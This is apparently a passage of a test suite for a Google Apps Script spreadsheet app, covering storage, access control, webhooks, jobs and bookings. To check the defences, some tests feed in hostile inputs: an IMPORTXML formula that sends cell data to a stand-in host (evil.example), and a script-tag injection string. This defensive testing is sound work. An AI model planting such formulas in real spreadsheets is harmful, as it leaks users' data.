  run("PropertiesService.getScriptProperties().setProperty('SPREADSHEET_ID', 'data-ss')");
  run('setupDatabase()');
  assert.equal(state.scriptProps.get('SPREADSHEET_ID'), 'data-ss', 'a hand-set id is kept');
  assert.equal(state.scriptProps.get('APP_SCRIPT_ID'), 'fake-script-id', 'and stamped, so a later copy is recognised');

  run("PropertiesService.getScriptProperties().setProperty('SPREADSHEET_ID', 'someone-elses-ss'); SPREADSHEET_CACHE_ = null;");
  const res = run(`api('records.list', { table: 'Customers' })`);
  assert.equal(res.ok, false);
  assert.equal(res.error.code, 'CONFIG');
  assert.match(res.error.message, /cannot open its spreadsheet \(SPREADSHEET_ID\)\. Share that file with the account the app runs as/);
  assert.doesNotMatch(JSON.stringify(res), /someone-elses|permission to access/, 'neither the id nor Google\'s text reaches the page');
});

test('app ids: a copied project ignores the ids it inherited — a bound copy re-pins its own file, a standalone copy refuses', () => {
  const original = { APP_SCRIPT_ID: 'original-script', SPREADSHEET_ID: 'original-ss', WEB_APP_URL: 'https://script.google.com/macros/s/ORIGINAL/exec' };
  const inherit = (state) => Object.entries(original).forEach(([k, v]) => state.scriptProps.set(k, v));

  // Bound copy (File → Make a copy of the spreadsheet): the original's file is never opened.
  const bound = loadGs(BACKEND_FILES, { scriptId: 'copy-script', refusedSpreadsheetIds: ['original-ss'] });
  inherit(bound.state);
  assert.equal(bound.run('getSpreadsheet_().getId()'), 'fake-ss', 'its own container, before any re-pin');
  assert.equal(bound.run('publicAppUrl_()'), '', 'never the original\'s link');
  const report = bound.run('setupDatabase()');
  assert.ok(report.some(line => /This project is a copy/.test(line)), report.join(' | '));
  const ids = (state) => Object.fromEntries(['APP_SCRIPT_ID', 'SPREADSHEET_ID', 'WEB_APP_URL'].filter(k => state.scriptProps.has(k)).map(k => [k, state.scriptProps.get(k)]));
  assert.deepEqual(ids(bound.state), { APP_SCRIPT_ID: 'copy-script', SPREADSHEET_ID: 'fake-ss' }, 'URL of the original removed');
  bound.state.webAppUrl = 'https://script.google.com/macros/s/COPY/exec';
  bound.run(`doGet({ parameter: {} })`);
  assert.equal(bound.state.scriptProps.get('WEB_APP_URL'), 'https://script.google.com/macros/s/COPY/exec');

  // Standalone copy: nothing to re-pin from, so it says so instead of opening the original's file.
  const alone = loadGs(BACKEND_FILES, { scriptId: 'copy-2', noContainer: true, refusedSpreadsheetIds: ['original-ss'] });
  inherit(alone.state);
  assert.throws(() => alone.run('getSpreadsheet_()'), /copy of another one.*set the Script Property SPREADSHEET_ID and delete APP_SCRIPT_ID/);
  const pinned = JSON.parse(alone.run('JSON.stringify(pinAppIds_())'));
  assert.deepEqual(pinned.removed.sort(), ['SPREADSHEET_ID', 'WEB_APP_URL']);
  assert.deepEqual(ids(alone.state), { APP_SCRIPT_ID: 'copy-2' });
  assert.throws(() => alone.run('getSpreadsheet_()'), /No spreadsheet available/);
  alone.state.spreadsheetsById['copy-ss'] = alone.state.spreadsheet;
  alone.run("PropertiesService.getScriptProperties().setProperty('SPREADSHEET_ID', 'copy-ss')");
  assert.equal(alone.run('getSpreadsheet_().getId()'), 'fake-ss', 'the id set by hand opens (fake returns the app sheet)');
});

test('app ids: getSpreadsheet_ auto-pins bound container and syncAppIds / autoSetupAllAtOnce synchronize config', () => {
  const { run, state } = loadGs(BACKEND_FILES, { scriptId: 'fresh-bound' });
  assert.equal(state.scriptProps.has('SPREADSHEET_ID'), false);
  // getSpreadsheet_ auto-pins bound container immediately
  const id = run('getSpreadsheet_().getId()');
  assert.equal(id, 'fake-ss');
  assert.equal(state.scriptProps.get('SPREADSHEET_ID'), 'fake-ss');
  assert.equal(state.scriptProps.get('SCRIPT_ID'), 'fresh-bound');
  assert.equal(state.scriptProps.get('APP_SCRIPT_ID'), 'fresh-bound');

  // syncAppIds reports and verifies
  const sync = run('syncAppIds()');
  assert.equal(sync.spreadsheetId, 'fake-ss');
  assert.equal(sync.scriptId, 'fresh-bound');

  // autoSetupAllAtOnce initializes database and triggers
  const lines = run('autoSetupAllAtOnce()');
  assert.ok(lines.some(l => /Starting master auto-setup/.test(l)));
  assert.ok(state.spreadsheet.getSheetByName('Customers'), 'database sheets created');
});

test('WebApp framing: XFrameOptionsMode defaults to DEFAULT and honours ALLOW_EMBED for Google Sites', () => {
  const { run, state } = fresh({ scriptId: 'sites-embed-1' });
  const denied = loadGs(BACKEND_FILES, { scriptId: 'sites-embed-2', activeUser: () => 'stranger@example.com' });
  // Default: safe DEFAULT mode blocks framing on both rendered pages and access-denied responses.
  assert.equal(run(`doGet({ parameter: {} }).xfo`), 'DEFAULT');
  state.htmlFiles = new Set([]); // missing page fallback
  assert.equal(run(`doGet({ parameter: {} }).xfo`), 'DEFAULT');
  assert.equal(denied.run(`doGet({ parameter: { page: 'Users' } }).xfo`), 'DEFAULT');

  // Script Property ALLOW_EMBED=true switches pages (and Google Site URL in WEB_APP_URL stays intact) to ALLOWALL.
  state.htmlFiles = null;
  run("PropertiesService.getScriptProperties().setProperty('ALLOW_EMBED', 'true')");
  run("PropertiesService.getScriptProperties().setProperty('WEB_APP_URL', 'https://sites.google.com/view/acme-portal')");
  state.webAppUrl = 'https://script.google.com/macros/s/SITE1/exec';
  assert.equal(run(`doGet({ parameter: {} }).xfo`), 'ALLOWALL');
  assert.equal(run('publicAppUrl_()'), 'https://sites.google.com/view/acme-portal', 'hand-set Google Site URL is kept for outbound links');
  assert.equal(JSON.parse(state.lastTemplate.bootJson).baseUrl, 'https://script.google.com/macros/s/SITE1/exec');
  state.htmlFiles = new Set([]);
  assert.equal(run(`doGet({ parameter: {} }).xfo`), 'ALLOWALL');

  // Explicit false overrides even when APP.ALLOW_EMBED is false/true.
  run("PropertiesService.getScriptProperties().setProperty('ALLOW_EMBED', 'false')");
  state.htmlFiles = null;
  assert.equal(run(`doGet({ parameter: {} }).xfo`), 'DEFAULT');
});

// ------------------------------------------------------------ Db
test('create validates, stores untrusted text safely and returns client-safe values', () => {
  const { run, state } = fresh();
  const bad = run(`api('records.create', { table: 'Customers', record: { email: 'not-an-email' } })`);
  assert.equal(bad.ok, false);
  assert.equal(bad.error.code, 'VALIDATION');
  assert.ok(bad.error.details.name && bad.error.details.email);

  const rec = ok(run(`api('records.create', { table: 'Customers', record: { name: '=IMPORTXML("https://evil.example/?"&A1,"//a")', email: 'Asha@Example.com', phone: '098765 43210', role: 'admin' } })`));
  assert.equal(rec.email, 'asha@example.com');
  assert.equal(rec.phone, '919876543210');
  assert.equal(typeof rec.createdAt, 'string', 'dates must be ISO strings for google.script.run');
  assert.equal(rec.role, undefined, 'unknown input keys must be dropped');
  const sheet = state.spreadsheet.getSheetByName('Customers');
  const formulas = sheet.getRange(2, 1, 1, sheet.getLastColumn()).getFormulas()[0];
  assert.ok(formulas.every(f => f === ''), 'no cell may become a formula');
  assert.equal(sheet.getRange(2, 2).getValue(), '=IMPORTXML("https://evil.example/?"&A1,"//a")');
});

test('update writes only changed cells, keeps formulas, detects conflicts', () => {
  const { run, state } = fresh();
  const p = ok(run(`api('records.create', { table: 'Products', record: { sku: 'MAT-01', name: 'Yoga mat', price: 1200, stock: 4 } })`));
  const sheet = state.spreadsheet.getSheetByName('Products');
  assert.equal(sheet.getRange(2, 8).getFormulas()[0][0], '=E2*F2', 'computed column gets its per-row formula');
  const writesBefore = state.spreadsheet.stats.writes;
  const start = Date.now(); while (Date.now() === start) {}
  const u = ok(run(`api('records.update', { table: 'Products', id: '${p.id}', patch: { stock: 10 }, expectedUpdatedAt: '${p.updatedAt}' })`));
  assert.equal(u.stock, 10);
  // stock (F) and updatedAt (K) are not contiguous → 2 small writes, nothing else touched
  assert.equal(state.spreadsheet.stats.writes - writesBefore, 2);
  assert.equal(sheet.getRange(2, 8).getFormulas()[0][0], '=E2*F2', 'formula must survive');
  const stale = run(`api('records.update', { table: 'Products', id: '${p.id}', patch: { stock: 11 }, expectedUpdatedAt: '${p.updatedAt}' })`);
  assert.equal(stale.ok, false);
  assert.equal(stale.error.code, 'CONFLICT');
});

test('bulk update and bulk delete use one lock and respect validation', () => {
  const { run, state } = fresh();
  const recs = run(`Db.createMany('Customers', [{ name: 'A' }, { name: 'B' }, { name: 'C' }])`);
  const ids = JSON.stringify(recs.slice(0, 2).map(r => r.id));
  const before = state.lockAcquisitions;
  const res = ok(run(`api('records.bulkUpdate', { table: 'Customers', ids: ${ids}, patch: { status: 'Active' } })`));
  assert.equal(res.updated, 2);
  assert.equal(state.lockAcquisitions - before, 1, 'one lock for the whole batch');
  assert.equal(run(`api('records.bulkUpdate', { table: 'Customers', ids: ${ids}, patch: { status: 'Bogus' } })`).error.code, 'VALIDATION');
  const del = ok(run(`api('records.bulkDelete', { table: 'Customers', ids: ${ids} })`));
  assert.equal(del.removed, 2);
  assert.equal(del.archived, true);
  assert.equal(ok(run(`api('records.list', { table: 'Customers' })`)).total, 1);
  assert.equal(run(`api('records.bulkDelete', { table: 'Customers', ids: [] })`).error.code, 'VALIDATION');
});

test('unique fields are enforced', () => {
  const { run } = fresh();
  ok(run(`api('records.create', { table: 'Customers', record: { name: 'A', email: 'a@example.com' } })`));
  const dup = run(`api('records.create', { table: 'Customers', record: { name: 'B', email: 'A@example.com' } })`);
  assert.equal(dup.ok, false);
  assert.equal(dup.error.details.email, 'Already exists.');
});

test('updateWhere restores formulas and re-protects text that looks like a formula', () => {
  const { run, state } = fresh();
  run(`Db.createMany('Customers', [{ name: 'A', status: 'Lead', notes: '=1+1' }, { name: 'B', status: 'Lead' }, { name: 'C', status: 'Active' }])`);
  const sheet = state.spreadsheet.getSheetByName('Customers');
  const notesCol = sheet.getRange(1, 1, 1, sheet.getLastColumn()).getValues()[0].indexOf('notes') + 1;
  const statusCol = sheet.getRange(1, 1, 1, sheet.getLastColumn()).getValues()[0].indexOf('status') + 1;
  sheet.getRange(3, notesCol).setValue('=LEN(B3)'); // a human-entered formula in a column we will rewrite
  const n = run(`Db.updateWhere('Customers', r => { if (r.status !== 'Lead') return false; r.status = 'Active'; r.notes = r.notes; })`);
  assert.equal(n, 2);
  assert.equal(sheet.getRange(2, statusCol).getValue(), 'Active');
  assert.equal(sheet.getRange(3, notesCol).getFormulas()[0][0], '=LEN(B3)', 'existing formula restored');
  assert.equal(sheet.getRange(2, notesCol).getFormulas()[0][0], '', 'text "=1+1" must stay text');
  assert.equal(sheet.getRange(2, notesCol).getValue(), '=1+1');
});

test('query searches, filters, sorts and paginates on the server', () => {
  const { run } = fresh();
  run(`Db.createMany('Payments', Array.from({ length: 60 }, (_, i) => ({
    customerName: 'Client ' + i, amount: 100 + i, dueDate: '2026-0' + (1 + (i % 9)) + '-15', status: i % 3 === 0 ? 'Paid' : 'Due'
  })))`);
  const page = ok(run(`api('records.list', { table: 'Payments', query: { search: 'client 1', filters: { status: 'Due' }, sort: { field: 'amount', dir: 'desc' }, page: 1, pageSize: 5 } })`));
  assert.equal(page.pageSize, 5);
  assert.ok(page.rows.every(r => r.customerName.toLowerCase().includes('client 1') && r.status === 'Due'));
  assert.ok(page.rows[0].amount >= page.rows[1].amount);
  const range = ok(run(`api('records.list', { table: 'Payments', query: { filters: { dueDate: { gte: '2026-03-01', lte: '2026-03-31' } }, pageSize: 100 } })`));
  assert.ok(range.total > 0 && range.rows.every(r => r.dueDate.startsWith('2026-03')));
  const badField = run(`api('records.list', { table: 'Payments', query: { filters: { secret: 1 } } })`);
  assert.equal(badField.error.code, 'VALIDATION');
});

test('row-level access: customers only see their own rows', () => {
  let user = 'owner@example.com';
  const { run } = fresh({ activeUser: () => user });
  run(`Db.createMany('Users', [{ email: 'cust1@example.com', role: 'customer' }, { email: 'cust2@example.com', role: 'customer' }]); Auth.invalidate();`);
  run(`Db.createMany('Payments', [
    { customerName: 'One', customerEmail: 'cust1@example.com', amount: 10, dueDate: '2026-11-01' },
    { customerName: 'Two', customerEmail: 'cust2@example.com', amount: 20, dueDate: '2026-11-01' }])`);
  user = 'cust1@example.com';
  const mine = ok(run(`api('records.list', { table: 'Payments' })`));
  assert.equal(mine.total, 1);
  assert.equal(mine.rows[0].customerName, 'One');
  const write = run(`api('records.create', { table: 'Payments', record: { customerName: 'X', amount: 1, dueDate: '2026-11-01' } })`);
  assert.equal(write.error.code, 'FORBIDDEN', 'ownRows ops for Payments are read-only');
  user = 'stranger@example.com';
  assert.equal(run(`api('records.list', { table: 'Payments' })`).error.code, 'FORBIDDEN');
  user = '';
  assert.equal(run(`api('records.list', { table: 'Customers' })`).error.code, 'FORBIDDEN', 'blank email (execute-as-me visitor) has no role');
});

test('sheet.selection returns the selected row as a client-safe record, respecting access', () => {
  let user = 'owner@example.com';
  const { run, state } = fresh({ activeUser: () => user });
  const created = ok(run(`api('records.create', { table: 'Customers', record: { name: 'Asha Test', email: 'asha@example.com' } })`));
  const ss = state.spreadsheet;
  assert.equal(ok(run(`api('sheet.selection')`)).reason, 'no_selection');
  ss.select_('Customers', 1);
  assert.equal(ok(run(`api('sheet.selection')`)).reason, 'header_row');
  ss.select_('Customers', 2, 3);
  const sel = ok(run(`api('sheet.selection')`));
  assert.equal(sel.table, 'Customers');
  assert.equal(sel.row, 2);
  assert.equal(sel.record.id, created.id);
  assert.equal(typeof sel.record.createdAt, 'string', 'dates cross google.script.run as ISO strings');
  ss.select_('Customers', 40);
  assert.equal(ok(run(`api('sheet.selection')`)).reason, 'empty_row');
  ss.select_('_Logs', 2);
  assert.equal(ok(run(`api('sheet.selection')`)).reason, 'not_a_table');
  ss.select_('Customers', 2);
  user = 'stranger@example.com';
  const denied = ok(run(`api('sheet.selection')`));
  assert.equal(denied.reason, 'forbidden');
  assert.equal(denied.record, null);
});

test('api envelope: unknown actions, internal errors and hidden tables', () => {
  const { run } = fresh();
  assert.equal(run(`api('nope', {})`).error.code, 'NOT_FOUND');
  assert.equal(run(`api('records.list', { table: 'constructor' })`).error.code, 'NOT_FOUND');
  run(`API_ROUTES['test.crash'] = { role: 'none', handler: () => { throw new Error('secret sheet id 123'); } }`);
  const crash = run(`api('test.crash', {})`);
  assert.equal(crash.error.code, 'INTERNAL');
  assert.ok(!crash.error.message.includes('secret'), 'internal error text must not leak');
  assert.ok(crash.error.message.includes(crash.requestId));
});

test('nested Db.withLock_ does not release the outer lock', () => {
  const { run, state } = fresh();
  run(`Db.withLock_(() => { Db.create('Customers', { name: 'inner' }); globalThis.__held = LockService.getScriptLock().hasLock(); })`);
  assert.equal(run('globalThis.__held'), true);
  assert.equal(state.lockHeld, false, 'released after the outer section');
});

test('BUSY when the lock cannot be acquired', () => {
  const { run, state } = fresh();
  state.lockContention = true;
  assert.equal(run(`api('records.create', { table: 'Customers', record: { name: 'x' } })`).error.code, 'BUSY');
});

// ------------------------------------------------------------ utils
test('normalizePhone_ fixes the original ordering bug and handles prefixes', () => {
  const { run } = fresh();
  const cases = {
    '9876543210': '919876543210',
    '09876543210': '919876543210',      // original code returned 9876543210 (no country code)
    '+91 98765 43210': '919876543210',
    '919876543210': '919876543210',
    '+1 (415) 555-2671': '14155552671',
    '0044 20 7946 0958': '442079460958',
    '12345': '',
    '': ''
  };
  for (const [input, expected] of Object.entries(cases)) {
    assert.equal(run(`normalizePhone_(${JSON.stringify(input)})`), expected, input);
  }
});

test('toClientSafe_ converts nested Dates and drops functions', () => {
  const { run } = fresh();
  const out = run(`toClientSafe_({ a: new Date('2026-01-02T03:04:05Z'), b: [new Date(NaN), () => 1], c: { d: undefined, e: Infinity } })`);
  assert.deepEqual(JSON.parse(JSON.stringify(out)), { a: '2026-01-02T03:04:05.000Z', b: [null, null], c: { d: null, e: null } });
});

test('parseDateInput_ uses the project time zone, not UTC', () => {
  const { run } = fresh();
  assert.equal(run(`parseDateInput_('2026-10-17').toISOString()`), '2026-10-16T18:30:00.000Z'); // midnight IST
  assert.equal(run(`parseDateInput_('2026-10-17T09:30').toISOString()`), '2026-10-17T04:00:00.000Z');
  assert.equal(run(`parseDateInput_('17/10/2026')`), null);
});

test('toCsv_ quotes cells, guards formula injection, keeps negative numbers', () => {
  const { run } = fresh();
  const csv = run(`toCsv_(['a', 'b', 'c'], [{ a: 'x,"y"', b: '=HYPERLINK("http://e")', c: -5 }])`);
  assert.equal(csv, 'a,b,c\r\n"x,""y""","\'=HYPERLINK(""http://e"")",-5');
});

// ------------------------------------------------------------ Http
test('Http does not retry 4xx, retries 503 with backoff, honours Retry-After', () => {
  const { run, state } = fresh();
  state.fetchResponder = () => ({ status: 404, body: 'nope' });
  assert.throws(() => run(`Http.request('https://api.example.com/x')`), /HTTP 404/);
  assert.equal(state.fetchCalls.length, 1, '404 must not be retried (original module retried it)');

  state.fetchCalls = []; state.sleptMs = 0;
  state.fetchResponder = (url, p, n) => (n < 3 ? { status: 503, body: '', headers: { 'Retry-After': '3' } } : { status: 200, body: { ok: 1 } });
  const res = run(`Http.json('https://api.example.com/x')`);
  assert.deepEqual(JSON.parse(JSON.stringify(res)), { ok: 1 });
  assert.equal(state.fetchCalls.length, 3);
  assert.ok(state.sleptMs >= 6000, 'Retry-After (3 s) honoured twice');

  state.fetchCalls = [];
  state.fetchResponder = () => ({ status: 500, body: '' });
  assert.throws(() => run(`Http.request('https://api.example.com/pay', { method: 'post', payload: { a: 1 } })`));
  assert.equal(state.fetchCalls.length, 1, 'non-idempotent POST is not retried on 500');
  assert.equal(state.fetchCalls[0].params.contentType, 'application/json');
  assert.equal(state.fetchCalls[0].params.payload, '{"a":1}');

  state.fetchCalls = [];
  state.fetchResponder = (u, p, n) => (n === 1 ? new Error('Address unavailable') : { status: 200, body: '{}' });
  run(`Http.request('https://api.example.com/x')`);
  assert.equal(state.fetchCalls.length, 2, 'network errors are retried');
});

test('Http.paginate stops at the deadline and returns a resumable cursor', () => {
  const { run } = fresh();
  const r = run(`Http.paginate(c => ({ items: [Number(c || 0)], next: String(Number(c || 0) + 1) }), { maxPages: 5 })`);
  assert.equal(r.items.length, 5);
  assert.equal(r.complete, false);
  assert.equal(r.next, '5');
});

// ------------------------------------------------------------ Webhooks
test('doPost authenticates, buffers, de-duplicates and never stores the key', () => {
  const { run, state } = fresh();
  run(`PropertiesService.getScriptProperties().setProperty('WEBHOOK_KEY_GENERIC', 's3cret')`);
  const post = (key, body) => JSON.parse(run(`doPost({ parameter: { source: 'generic', key: ${JSON.stringify(key)} }, postData: { type: 'application/json', contents: ${JSON.stringify(JSON.stringify(body))} } }).getContent()`));
  assert.deepEqual(post('wrong', { id: 'e1' }), { ok: false, error: 'unauthorized' });
  assert.equal(state.spreadsheet.getSheetByName('_Inbox').getLastRow(), 1, 'rejected event not stored');
  assert.deepEqual(post('s3cret', { id: 'e1', type: 'ping', note: '=cmd()', key: 'leak' }), { ok: true });
  assert.deepEqual(post('s3cret', { id: 'e1', type: 'ping' }), { ok: true, duplicate: true });
  const rows = state.spreadsheet.getSheetByName('_Inbox').toObjects();
  assert.equal(rows.length, 1);
  assert.equal(rows[0].status, 'NEW');
  assert.ok(!rows[0].payload.includes('leak'), 'secret key removed from payload');
});

test('doPost handles api and relay actions directly (multi-account Web App relay)', () => {
  const { run } = fresh();
  const post = (source, body) => JSON.parse(run(`doPost({ parameter: { source: ${JSON.stringify(source)} }, postData: { type: 'application/json', contents: ${JSON.stringify(JSON.stringify(body))} } }).getContent()`));
  const res = post('api', { action: 'session.get' });
  assert.equal(res.ok, true);
  assert.equal(res.data.email, 'owner@example.com');
  const missing = post('relay', {});
  assert.deepEqual(missing, { ok: false, error: 'missing_action' });
});

test('processInbox runs handlers once, marks duplicates, retries then fails', () => {
  const { run, state } = fresh();
  run(`PropertiesService.getScriptProperties().setProperty('WEBHOOK_KEY_GENERIC', 'k')`);
  const post = (body) => run(`doPost({ parameter: { source: 'generic', key: 'k' }, postData: { type: 'application/json', contents: ${JSON.stringify(JSON.stringify(body))} } })`);
  post({ id: 'a', type: 'ok' });
  state.cache.clear(); // cache evicted → duplicate reaches the sheet
  post({ id: 'a', type: 'ok' });
  post({ id: 'b', type: 'boom' });
  run(`globalThis.__calls = []; getInboxHandlers_ = () => ({ 'generic:ok': (p, m) => __calls.push(m.eventId), 'generic:boom': () => { throw new Error('downstream down'); } })`);
  run('processInbox()');
  let rows = state.spreadsheet.getSheetByName('_Inbox').toObjects();
  assert.deepEqual(rows.map(r => r.status), ['DONE', 'DUPLICATE', 'RETRY']);
  assert.deepEqual(JSON.parse(JSON.stringify(run('__calls'))), ['a']);
  for (let i = 0; i < 5; i++) run('processInbox()');
  rows = state.spreadsheet.getSheetByName('_Inbox').toObjects();
  assert.equal(rows[2].status, 'FAILED');
  assert.equal(rows[2].attempts, 5);
  assert.equal(run(`isLeaseActive_('inbox')`), false, 'lease released');
});

test('Meta verification returns the challenge only for the right token', () => {
  const { run } = fresh();
  run(`PropertiesService.getScriptProperties().setProperty('WEBHOOK_VERIFY_TOKEN', 'vt')`);
  assert.equal(run(`doGet({ parameter: { 'hub.mode': 'subscribe', 'hub.verify_token': 'vt', 'hub.challenge': '123' } }).getContent()`), '123');
  assert.equal(run(`doGet({ parameter: { 'hub.mode': 'subscribe', 'hub.verify_token': 'x', 'hub.challenge': '123' } }).getContent()`), 'forbidden');
});

// ------------------------------------------------------------ Jobs
test('jobs run to completion with progress and clean up the kick trigger', () => {
  const { run, state } = fresh();
  run(`Db.createMany('Customers', Array.from({ length: 450 }, (_, i) => ({ name: 'C' + i, email: i % 10 === 0 ? '' : 'c' + i + '@example.com' })))`);
  const job = ok(run(`api('jobs.start', { type: 'auditMissingEmails', params: { table: 'Customers' } })`));
  assert.equal(job.status, 'QUEUED');
  assert.equal(state.triggers.filter(t => t.getHandlerFunction() === 'runJobs').length, 1, 'kick trigger created');
  run('runJobs()');
  const done = ok(run(`api('jobs.get', { id: '${job.id}' })`));
  assert.equal(done.status, 'DONE');
  assert.equal(done.processed, 450);
  assert.equal(done.percent, 100);
  assert.equal(done.message, '45 rows missing email');
  assert.equal(state.triggers.length, 0, 'kick trigger deleted');
  assert.equal(state.scriptProps.get('JOBS_PENDING'), undefined);
});

test('jobs pause at the time budget and resume from the checkpoint', () => {
  const { run } = fresh();
  run(`JOB_HANDLERS.slow = { step: (job) => { const t = Date.now(); while (Date.now() - t < 25) {} const c = Number(job.cursor || 0) + 1; return { cursor: c, processed: 1, total: 6, done: c >= 6 }; } }; JOBS_CONFIG.BUDGET_MS = 60;`);
  const job = run(`Jobs.enqueue('slow', {}, null)`);
  run('runJobs()');
  const mid = run(`Jobs.get('${job.id}')`);
  assert.equal(mid.status, 'RUNNING');
  assert.ok(mid.processed >= 1 && mid.processed < 6, 'paused part-way: ' + mid.processed);
  for (let i = 0; i < 10 && run(`Jobs.get('${job.id}').status`) !== 'DONE'; i++) run('runJobs()');
  const end = run(`Jobs.get('${job.id}')`);
  assert.equal(end.status, 'DONE');
  assert.equal(end.processed, 6, 'each chunk counted exactly once');
});

test('failing jobs back off, retry, then fail; client cannot start internal jobs', () => {
  const { run } = fresh();
  run(`JOB_HANDLERS.flaky = { maxAttempts: 2, step: () => { throw new Error('API down'); } }`);
  const job = run(`Jobs.enqueue('flaky', {}, null)`);
  run('runJobs()');
  let j = run(`Jobs.get('${job.id}')`);
  assert.equal(j.status, 'QUEUED');
  assert.equal(j.attempts, 1);
  run('runJobs()'); // still inside back-off window → not picked
  assert.equal(run(`Jobs.get('${job.id}').attempts`), 1);
  run(`(() => { const f = Jobs.find_('${job.id}'); Jobs.setFields_(f.row, { leaseUntil: 0 }); })()`);
  run('runJobs()');
  j = run(`Jobs.get('${job.id}')`);
  assert.equal(j.status, 'FAILED');
  const denied = run(`api('jobs.start', { type: 'flaky' })`);
  assert.equal(denied.error.code, 'FORBIDDEN');
});

test('APP_JOB_HANDLERS declared in a file loaded before Jobs.gs are found at call time', () => {
  const env = loadGs(['tests/fixtures/AppJobs.gs', ...BACKEND_FILES]);
  env.run('setupDatabase()');
  const job = ok(env.run(`api('jobs.start', { type: 'countToThree' })`));
  env.run('runJobs()');
  const done = env.run(`Jobs.get('${job.id}')`);
  assert.equal(done.status, 'DONE');
  assert.equal(done.processed, 3);
  assert.equal(done.message, 'Counted 3');
  assert.equal(env.run(`api('jobs.start', { type: 'nope' })`).error.code, 'NOT_FOUND');
  assert.equal(env.run(`api('jobs.start', { type: 'hasOwnProperty' })`).error.code, 'NOT_FOUND');
});

test('cancel stops a queued job', () => {
  const { run } = fresh();
  const job = ok(run(`api('jobs.start', { type: 'auditMissingEmails', params: {} })`));
  assert.equal(ok(run(`api('jobs.cancel', { id: '${job.id}' })`)).status, 'CANCELLED');
  run('runJobs()');
  assert.equal(run(`Jobs.get('${job.id}').status`), 'CANCELLED');
});

// ------------------------------------------------------------ Triggers
test('installAll is idempotent and validates everyMinutes', () => {
  const { run, state } = fresh();
  run('Triggers.installAll()');
  run('Triggers.installAll()');
  assert.equal(state.triggers.length, 3);
  assert.throws(() => run(`Triggers.create_({ handler: 'x', type: 'minutes', every: 2 })`), /everyMinutes must be one of/);
  const list = run('Triggers.list()');
  assert.equal(list.find(t => t.handler === 'dailyMaintenance').schedule, 'Daily, 3:00–3:59 (Asia/Kolkata)');
});

// ------------------------------------------------------------ Domain routes
test('approvals: no self-approval, single decision, escaped email', () => {
  let user = 'owner@example.com';
  const { run, state } = fresh({ activeUser: () => user });
  run(`Db.createMany('Users', [{ email: 'emp@example.com', role: 'viewer' }, { email: 'mgr@example.com', role: 'editor' }]); Auth.invalidate();`);
  user = 'emp@example.com';
  const req = ok(run(`api('requests.submit', { record: { title: '<script>alert(1)</script> laptop', type: 'Purchase', amount: 900, status: 'Approved' } })`));
  assert.equal(req.status, 'Submitted', 'client cannot set readOnly status');
  assert.equal(req.requester, 'emp@example.com');
  assert.equal(run(`api('requests.decide', { id: '${req.id}', decision: 'Approved' })`).error.code, 'FORBIDDEN', 'viewer cannot decide');
  user = 'mgr@example.com';
  const d = ok(run(`api('requests.decide', { id: '${req.id}', decision: 'Approved', note: 'ok' })`));
  assert.equal(d.status, 'Approved');
  assert.equal(d.approver, 'mgr@example.com');
  assert.equal(run(`api('requests.decide', { id: '${req.id}', decision: 'Rejected', note: 'too late' })`).error.code, 'CONFLICT');
  const inbox = ok(run(`api('requests.list', { view: 'inbox' })`));
  assert.equal(inbox.length, 0, 'decided requests leave the inbox');
  assert.ok(state.mail[0].htmlBody.includes('&lt;script&gt;'), 'email body escaped');
  user = 'mgr@example.com';
  const own = ok(run(`api('requests.submit', { record: { title: 'My leave', type: 'Leave' } })`));
  assert.equal(run(`api('requests.decide', { id: '${own.id}', decision: 'Approved' })`).error.code, 'FORBIDDEN', 'self-approval blocked');
  user = 'emp@example.com';
  const second = ok(run(`api('requests.submit', { record: { title: 'Desk lamp', type: 'Purchase', amount: 900 } })`));
  user = 'mgr@example.com';
  assert.equal(run(`api('requests.decide', { id: '${second.id}', decision: 'Rejected' })`).error.details.note, 'Required when rejecting.');
  user = 'emp@example.com';
  assert.deepEqual(JSON.parse(JSON.stringify(ok(run(`api('requests.list', { view: 'all' })`)))).map(r => r.requester), ['emp@example.com', 'emp@example.com'], 'viewers only see their own requests');
});

test('booking: availability excludes calendar events, prevents double booking, cleans up on failure', () => {
  const { run, state } = fresh();
  const day = run(`formatDate_(new Date(Date.now() + 2 * 86400000), 'yyyy-MM-dd')`);
  state.calendarEvents.push({ id: 'busy', title: 'Busy', start: run(`parseDateInput_('${day}T10:00')`), end: run(`parseDateInput_('${day}T11:00')`) });
  const avail = ok(run(`api('appointments.availability', { date: '${day}', service: 'Follow-up' })`));
  const at = (hhmm) => avail.slots.find(s => s.label === hhmm);
  assert.equal(at('10:00 AM').available, false);
  assert.equal(at('9:00 AM').available, true);
  const slot = at('2:00 PM');
  const booked = ok(run(`api('appointments.book', { date: '${day}', service: 'Follow-up', start: '${slot.start}', customerName: 'Ravi' })`));
  assert.equal(booked.status, 'Confirmed');
  assert.equal(booked.calendarEventId, undefined, 'hidden field not sent to client');
  assert.equal(state.calendarEvents.length, 2);
  const again = run(`api('appointments.book', { date: '${day}', service: 'Follow-up', start: '${slot.start}', customerName: 'Mira' })`);
  assert.equal(again.error.code, 'CONFLICT');
  run(`globalThis.__realCreate = Db.create; Db.create = () => { throw new AppError('INTERNAL', 'sheet write failed'); }`);
  const slot2 = at('4:00 PM');
  assert.equal(run(`api('appointments.book', { date: '${day}', service: 'Follow-up', start: '${slot2.start}', customerName: 'Zed' })`).ok, false);
  assert.equal(state.calendarEvents.length, 2, 'orphan calendar event deleted');
});

test('appointments.range merges sheet rows and calendar busy blocks without titles', () => {
  const { run, state } = fresh();
  const day = run(`formatDate_(new Date(Date.now() + 3 * 86400000), 'yyyy-MM-dd')`);
  state.calendarEvents.push({ id: 'x', title: 'Private: dentist', start: run(`parseDateInput_('${day}T15:00')`), end: run(`parseDateInput_('${day}T16:00')`) });
  const slot = ok(run(`api('appointments.availability', { date: '${day}', service: 'Follow-up' })`)).slots.find(s => s.available);
  ok(run(`api('appointments.book', { date: '${day}', service: 'Follow-up', start: '${slot.start}', customerName: 'Ravi' })`));
  const from = run(`parseDateInput_('${day}').toISOString()`);
  const to = run(`new Date(parseDateInput_('${day}').getTime() + 86400000).toISOString()`);
  const res = ok(run(`api('appointments.range', { from: '${from}', to: '${to}' })`));
  assert.equal(res.appointments.length, 1);
  assert.equal(res.busy.length, 1, 'the event created for the appointment is not double-counted');
  assert.equal(res.busy[0].title, undefined, 'calendar titles never reach the client');
  assert.equal(run(`api('appointments.range', { from: '${from}', to: '2030-01-01T00:00:00Z' })`).error.code, 'VALIDATION');
});

test('public registration: honeypot, validation, throttle, reference, escaped email', () => {
  const { run, state } = fresh({ activeUser: '' }); // anonymous visitor of an "execute as me" web app
